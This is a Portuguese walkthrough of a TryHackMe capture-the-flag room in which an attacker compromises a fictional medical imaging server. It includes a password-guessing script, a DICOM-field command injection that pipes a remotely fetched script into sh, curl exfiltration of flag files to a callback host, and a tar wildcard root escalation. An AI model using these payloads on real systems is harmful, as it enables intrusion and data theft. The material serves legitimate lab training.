# Side Quest 3 - Doctor's Orders

Este guia acompanha a sala [SQ3: Doctor's Orders](https://tryhackme.com/room/sq3-doctors-orders-4dtbmvsp), do Advent of Cyber 2026. O caminho passa por pistas em uma rede social fictícia, um console DICOM, uma injeção de comandos no Orthanc e uma tarefa de backup que roda como `root`. A sala pede três respostas: o AE Title do PACS, a prova do usuário e a prova de administrador.

Use uma máquina Linux conectada à VPN do TryHackMe ou a AttackBox. A máquina própria ajuda a manter os scripts, os arquivos e o histórico entre sessões. Substitua os endereços dos exemplos pelos da sua instância. Os comandos abaixo são destinados à Lab Machine desta sala.

## 1. Reconhecer os serviços

Inicie a Lab Machine e copie o IP mostrado pela sala. Na máquina de ataque:

```bash
export TARGET='IP_DA_LAB_MACHINE'
nmap -Pn -p- -oN portas.txt "$TARGET"
nmap -Pn -sV -p 22,8080,11112 "$TARGET"
```

O portal Web responde em `http://<TARGET>:8080/`; a porta `11112` recebe associações DICOM. O SSH exige chave pública e não é necessário para o caminho descrito aqui. No portal, procure as páginas **Town Cryer**, **Handle Hunter**, **Trekkie** e **PeakBook**.

Os exemplos em Python usam `requests`, `pydicom` e `pynetdicom`. Se necessário, prepare um ambiente virtual no diretório de trabalho:

```bash
python3 -m venv .venv
. .venv/bin/activate
python -m pip install requests pydicom pynetdicom
```

## 2. Seguir as pistas até o AE Title

Pesquise `clinic` no Town Cryer. A postagem que menciona a clínica leva ao perfil `RidgeRunner_84`. O perfil cita `cherry pie` e a reutilização do mesmo nome de usuário. Outra discussão do Town Cryer, em `/towncryer/thread/7`, explica o padrão de senha: uma palavra das postagens seguida de um ano. O Handle Hunter confirma a presença do mesmo identificador em mais de um serviço.

Monte uma pequena lista de variações da palavra, sem espaço, com anos plausíveis. O formulário do PeakBook usa `login` e `password`; uma autenticação válida redireciona a requisição. Este exemplo indica qual combinação funcionou sem imprimir a senha:

```python
import os
import requests

base = f"http://{os.environ['TARGET']}:8080"
session = requests.Session()
for year in range(1970, 2027):
    for stem in ("cherrypie", "Cherrypie", "CherryPie"):
        response = session.post(
            base + "/peakbook/",
            data={"login": "RidgeRunner_84", "password": stem + str(year)},
            allow_redirects=False,
            timeout=5,
        )
        if response.status_code in (301, 302, 303):
            print("Variante e ano aceitos:", stem, year)
            raise SystemExit
```

Você pode salvar o bloco em `testar_peakbook.py` e executá-lo com `python3 testar_peakbook.py`. Faça o login no PeakBook com a combinação identificada. Na conversa com **Dr Will**, em `/peakbook/messages/11`, abra a imagem anexada. Se necessário, use o link `/peakbook/attachment/13` enquanto estiver autenticado. A foto do console DICOM contém dois valores distintos: **Called AE Title** do PACS e **Calling AE Title** do equipamento de imagem. Anote ambos. O primeiro é a resposta da tarefa; o segundo será usado no envio da imagem DICOM.

Se `echoscu` estiver disponível, confira o valor do PACS antes de responder:

```bash
export CALLED_AE='VALOR_DO_CALLED_AE_TITLE_DA_FOTO'
export CALLING_AE='VALOR_DO_CALLING_AE_TITLE_DA_FOTO'
echoscu -v -aec "$CALLED_AE" "$TARGET" 11112
```

Uma associação aceita e um C-ECHO bem-sucedido confirmam que o título corresponde ao serviço. A foto mostra também um endereço de configuração, mas use o IP da **Lab Machine** e a porta DICOM descoberta na instância atual. Insira o **Called AE Title** na primeira pergunta.

## 3. Enviar uma imagem DICOM e obter a prova do usuário

O serviço aceita imagens por C-STORE. O [script de envio DICOM](scripts/sq3_dicom_store.py), adaptado do teste usado nesta sala, cria uma imagem *Secondary Capture* de um pixel e permite definir `InstitutionName`. Clone este repositório e entre no diretório deste guia, ou baixe o script e ajuste o caminho usado nos comandos.

No Orthanc do alvo, o callback Lua arquiva a imagem recebida e lê o campo `InstitutionName`:

```lua
local site = tags["InstitutionName"] or "UNKNOWN"
os.execute(NOTIFY .. " " .. site .. " " .. instanceId)
```

O valor de `site` entra em um comando de shell sem tratamento. Por isso, uma substituição de comando nesse campo é executada pelo processo `orthanc`. Para observar a execução e receber as provas, escolha um endereço da sua máquina de ataque alcançável pelo alvo:

```bash
export CALLBACK_IP='IP_DA_SUA_MAQUINA_ALCANCAVEL_PELO_ALVO'
```

Mantenha o terminal que contém as variáveis `TARGET`, `CALLED_AE`, `CALLING_AE` e `CALLBACK_IP` para criar o arquivo `s` e enviar imagens. Abra outros dois terminais apenas para os servidores. No primeiro deles, entre no mesmo diretório de trabalho e inicie o servidor de arquivos. Ele entregará o script chamado `s`:

```bash
python3 -m http.server 9998 --bind 0.0.0.0
```

No segundo terminal adicional, mantenha um receptor HTTP para os resultados enviados pela Lab Machine:

```bash
python3 - <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer

class Receiver(BaseHTTPRequestHandler):
    def do_POST(self):
        size = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(size).decode(errors="replace")
        print(f"\n{self.path}\n{body}", flush=True)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK\n")

HTTPServer(("0.0.0.0", 9999), Receiver).serve_forever()
PY
```

Crie `s` para enviar a identidade do processo e a prova do usuário ao receptor. Execute este comando no mesmo diretório do servidor de arquivos:

```bash
cat > s <<EOF
#!/bin/sh
{ id; cat /var/lib/orthanc/user.txt; } |
    curl -fsS -m 10 -X POST --data-binary @- http://$CALLBACK_IP:9999/user
EOF
```

No terminal original, dentro do diretório deste guia, envie a imagem. O `printf` cria o texto da substituição de comando sem executá-lo na máquina local; `${IFS}` representa o espaço dentro do valor DICOM. O campo tem limite de 64 bytes.

```bash
export INSTITUTION="$(printf '$(curl${IFS}http://%s:9998/s|sh)' "$CALLBACK_IP")"
python scripts/sq3_dicom_store.py \
  --target "$TARGET" \
  --called-ae "$CALLED_AE" \
  --calling-ae "$CALLING_AE" \
  --institution "$INSTITUTION"
```

O C-STORE deve retornar `0x0000`. O receptor mostra `uid=... (orthanc)` e o conteúdo de `user.txt`. Use a prova recebida na segunda pergunta. Se o C-STORE funcionar, mas não houver retorno, confira se o alvo alcança `CALLBACK_IP` nas portas `9998` e `9999`, se os dois servidores estão ativos e se o arquivo `s` está no diretório servido.

## 4. Explorar o backup e obter a prova de administrador

Com execução como `orthanc`, consulte a configuração da tarefa e as permissões do diretório de arquivamento. Troque temporariamente o conteúdo de `s` por este script de enumeração e envie outra imagem com o mesmo comando DICOM:

```bash
cat > s <<EOF
#!/bin/sh
{
  id
  cat /etc/cron.d/orthanc-backup
  cat /opt/cypher-imaging/bin/backup-archive.sh
  ls -ld /var/lib/orthanc/archive
} | curl -fsS -m 10 -X POST --data-binary @- http://$CALLBACK_IP:9999/enum
EOF
```

A tarefa executa `/opt/cypher-imaging/bin/backup-archive.sh` como `root` a cada cinco minutos. O script entra em `/var/lib/orthanc/archive` e chama `tar czf /var/backups/orthanc-archive.tgz *`. O diretório pertence a `orthanc` e pode ser alterado por esse usuário. Como o `*` é expandido pelo shell, arquivos cujos nomes começam por `--` passam a ser interpretados pelo GNU tar como opções.

Prepare um script para a próxima execução do cron. Ele cria `payload.sh` e dois arquivos que viram as opções `--checkpoint=1` e `--checkpoint-action=exec=sh payload.sh` do tar. A ação de *checkpoint* executa `payload.sh` com os privilégios da tarefa de backup:

```bash
cat > s <<EOF
#!/bin/sh
set -eu
cd /var/lib/orthanc/archive
cat > payload.sh <<'ROOT_PAYLOAD'
#!/bin/sh
{ id; cat /root/root.txt; } |
    curl -fsS -m 10 -X POST --data-binary @- http://$CALLBACK_IP:9999/root
ROOT_PAYLOAD
chmod 0755 payload.sh
touch -- '--checkpoint=1' '--checkpoint-action=exec=sh payload.sh'
EOF
```

Envie outra imagem DICOM com o comando da seção 3. Aguarde a próxima execução da tarefa (até cinco minutos). O receptor deve mostrar `uid=0(root)` junto ao conteúdo de `root.txt`. Insira essa prova na terceira pergunta.

## 5. Remover os arquivos temporários

Depois de confirmar as três respostas, use o mesmo método de C-STORE para retirar apenas os arquivos criados no diretório do laboratório:

```bash
cat > s <<'EOF'
#!/bin/sh
cd /var/lib/orthanc/archive || exit 1
rm -f -- '--checkpoint=1' '--checkpoint-action=exec=sh payload.sh' \
  payload.sh
EOF
```

Envie uma última imagem com o comando DICOM da seção 3. Encerre os servidores locais e a Lab Machine quando não precisar mais deles.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the AE title? | `CCP...` |
| 1 | 2 | What is the user.txt flag? | `THM{th1...}` |
| 1 | 3 | What is the root.txt flag? | `THM{d4s...}` |

## Arquivos auxiliares

- [sq3_dicom_store.py](scripts/sq3_dicom_store.py) - cria e envia uma imagem DICOM mínima por C-STORE com o campo `InstitutionName` definido para o teste.

[Voltar às Side Quests de 2026](README.md)
